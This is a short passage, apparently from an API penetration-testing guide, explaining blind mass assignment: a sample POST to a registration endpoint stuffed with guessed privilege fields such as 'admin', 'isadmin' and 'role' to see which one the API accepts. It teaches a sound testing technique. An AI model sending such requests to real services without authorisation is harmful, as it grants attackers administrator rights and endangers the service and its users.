If you cannot find variable names in the locations discussed, you could per-
form a blind mass assignment attack. In such an attack, you’ll attempt to
brute-force possible variable names through fuzzing. Send a single request
with many possible variables, like the following, and see what sticks:

```http

POST /api/v1/register
--snip--
{
"username":"hAPI_hacker",
"email":"hapi@hacker.com",
"admin": true,
"admin":1,
"isadmin": true,
"role":"admin",
"role":"administrator",
"user_priv": "admin",
"password":"Password1!"
}
```

If an API is vulnerable, it might ignore the irrelevant variables and accept the variable that matches the expected name and format.